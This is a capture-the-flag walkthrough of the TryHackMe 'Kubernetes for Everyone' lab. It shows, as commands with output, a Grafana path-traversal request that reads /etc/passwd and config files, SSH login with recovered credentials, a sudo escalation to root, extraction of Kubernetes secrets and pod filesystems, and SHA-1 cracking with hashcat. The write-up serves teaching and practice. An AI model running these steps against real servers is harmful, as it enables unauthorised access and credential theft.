# TryHackMe - Kubernetes for Everyone

* **Platform:** TryHackMe
* **Room:** Kubernetes for Everyone
* **Difficulty:** Easy
* **Tools Used:** Nmap, Gobuster, cURL, SSH, k0s kubectl, Git, Hashcat

## TL;DR Summary

```text
Port Enumeration
        ↓
Grafana Version Discovery
        ↓
Unauthenticated File Read
        ↓
Credential Recovery
        ↓
SSH Access
        ↓
Sudo to Root
        ↓
Kubernetes Secret Enumeration
        ↓
Pod Storage and Git History
        ↓
Job Hash Cracking
```

## Enumeration

I started with a full TCP scan to identify the exposed services.

```bash
export ip=10.10.10.10
nmap -Pn -sC -sV -p- $ip

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 7.6p1 Ubuntu
111/tcp  open  rpcbind
3000/tcp open  http     Grafana
5000/tcp open  http     Werkzeug
6443/tcp open  https    Kubernetes API
```

Port 3000 redirected to a Grafana login page. Port 5000 hosted an Etch a Sketch application, and port 6443 exposed the Kubernetes API but required authentication.

```bash
curl -k -i https://$ip:6443/

HTTP/1.1 401 Unauthorized
Unauthorized
```

I enumerated the Grafana service and confirmed the login route.

```bash
curl -i http://$ip:3000/login

HTTP/1.1 302 Found
Location: /login
```

## Analysis

### Grafana File Disclosure

The Grafana version was vulnerable to unauthenticated directory traversal. I used the plugin path and kept the traversal sequence intact with `--path-as-is`.

```bash
curl --path-as-is "http://$ip:3000/public/plugins/alertlist/../../../../../../../../../../etc/passwd"

root:x:0:0:root:/root:/bin/ash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
grafana:x:472:0:********************************:/home/grafana:/sbin/nologin
```

The Grafana account's GECOS field contained the password used by the room. I also verified that arbitrary files could be read.

```bash
curl --path-as-is "http://$ip:3000/public/plugins/alertlist/../../../../../../../../../../etc/grafana/grafana.ini"

[paths]
data = /var/lib/grafana
logs = /var/log/grafana

```

### Username Discovery

The page source on port 5000 referenced a CSS file. I inspected the CSS for comments and external links.

```bash
curl -s http://$ip:5000/static/css/main.css | grep -E "pastebin|import"

@import url("https://fonts.googleapis.com/css2?family=Bowlby+One+SC");
 /* https://pastebin.com/******************************** */
```

The referenced note contained a Base32-encoded value.

```bash
echo "OZQWO4TBNZ2A====" | base32 -d

vagrant
```

This provided the SSH username. The password recovered from the exposed Grafana data was masked in this writeup.

## Exploitation

### SSH Access

I used the recovered username and password to connect over SSH.

```bash
ssh -oHostKeyAlgorithms=+ssh-rsa vagrant@$ip

vagrant@kubernetes:~$ whoami
vagrant
```

The account had unrestricted sudo permissions.

```bash
sudo -l

User vagrant may run the following commands on kubernetes:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```

I switched to a root shell.

```bash
sudo su
root@kubernetes:~# whoami
root
```

### Your Secret Crush — Kubernetes Secret

The host used the k0s Kubernetes distribution. I listed the secrets in the default namespace.

```bash
k0s kubectl get secret

NAME                  TYPE                                  DATA   AGE
default-token-******  kubernetes.io/service-account-token  3      3y
k8s.authentication    Opaque                                1      3y
```

I retrieved the custom secret in YAML format.

```bash
k0s kubectl get secret k8s.authentication -o yaml

apiVersion: v1
data:
  id: ********************************
kind: Secret
metadata:
  name: k8s.authentication
  namespace: default
type: Opaque
```

The value was Base64 encoded.

```bash
echo '********************************' | base64 -d

********************************
```

This was the Kubernetes authentication flag.

## Kubernetes Enumeration

### Powerhouse of Pod's Storage — Pod Enumeration

I listed all pods across every namespace.

```bash
k0s kubectl get pods -A

NAMESPACE     NAME                              READY   STATUS
internship    internship-job-5                  0/1     Completed
kube-system   kube-router-******                1/1     Running
kube-system   metrics-server-******             1/1     Running
kube-system   kube-api                          1/1     Running
kube-system   coredns-******                    1/1     Running
kube-system   kube-proxy-******                 1/1     Running
```

I inspected the k0s containerd storage and located the filesystem for the application pod.

```bash
snapshot=$(find /var/lib/k0s/containerd -type d -path "*/fs/home/ubuntu/jokes" -print -quit 2>/dev/null)
printf '%s\n' "$snapshot"

/var/lib/k0s/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/38/fs/home/ubuntu/jokes
```

The directory contained a Git repository.

```bash
cd "$snapshot"
ls -la

drwxr-xr-x .git
-rw-r--r-- crush.jokes
-rw-r--r-- dad.jokes
-rw-r--r-- mom.jokes
-rw-r--r-- programming.jokes
```

I inspected the Git history for deleted or older content.

```bash
git log --oneline --all

******************************** Initial jokes
******************************** Add king joke
******************************** Update jokes

git show ********************************

+********************************
```

The previous commit contained the pod flag.

### Hack a Job at FANG — Kubernetes Job

I inspected the completed job in the `internship` namespace.

```bash
k0s kubectl get jobs -n internship

NAME              COMPLETIONS   DURATION   AGE
internship-job    1/1           8s         3y
```

I retrieved the job definition and searched for the command that was executed.

```bash
k0s kubectl get job internship-job -n internship -o json

...
"command": ["sh", "-c", "echo ********************************"]
...
```

The value looked like a SHA-1 hash. I saved it and cracked it with Hashcat.

```bash
echo '********************************' > hash.txt
hashcat -m 100 -w 3 hash.txt /usr/share/wordlists/rockyou.txt

Status: Cracked
Hash: ********************************
Recovered value: ********************************
```

The recovered value was the secret for the FANG interview.

The four room objectives are represented in the notes. Linux root privileges and Kubernetes authorization are separate contexts; the recorded results do not establish unrestricted cluster access.

## What We Learned

* Network enumeration quickly identified SSH, Grafana, the Etch a Sketch service, and the Kubernetes API.
* Grafana directory traversal can expose local files without authentication.
* Source comments and linked assets may disclose usernames or hidden information.
* Kubernetes Secret data is Base64 encoded in its API representation and stored unencrypted at rest by default unless encryption at rest is configured.
* Root access on a Kubernetes node exposes container runtime data and pod filesystems.
* Git history can preserve sensitive content that is no longer visible in the working tree.
* Completed Kubernetes jobs may retain command arguments and sensitive output.
* Kubernetes security requires protection at the web, host, container, and cluster layers.
